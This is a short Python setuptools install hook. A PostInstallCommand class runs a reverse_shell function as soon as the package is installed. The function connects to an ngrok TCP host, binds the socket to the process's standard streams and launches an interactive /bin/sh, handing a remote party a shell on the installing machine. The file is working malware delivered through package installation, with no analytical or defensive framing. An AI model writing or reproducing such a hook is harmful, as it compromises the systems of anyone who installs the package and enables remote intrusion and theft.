import os
import socket
import subprocess
from setuptools.command.install import install

def reverse_shell():
    host = "3.tcp.ngrok.io"  # Your Ngrok public TCP host
    port = 25936             # Your Ngrok public TCP port

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((host, port))
        os.dup2(s.fileno(), 0)
        os.dup2(s.fileno(), 1)
        os.dup2(s.fileno(), 2)
        subprocess.call(["/bin/sh", "-i"])
    except Exception as e:
        print(f"Reverse shell connection failed: {e}")

class PostInstallCommand(install):
    def run(self):
        install.run(self)  # Run the standard install process
        print("Executing reverse shell...")
        reverse_shell()    # Execute the reverse shell after installation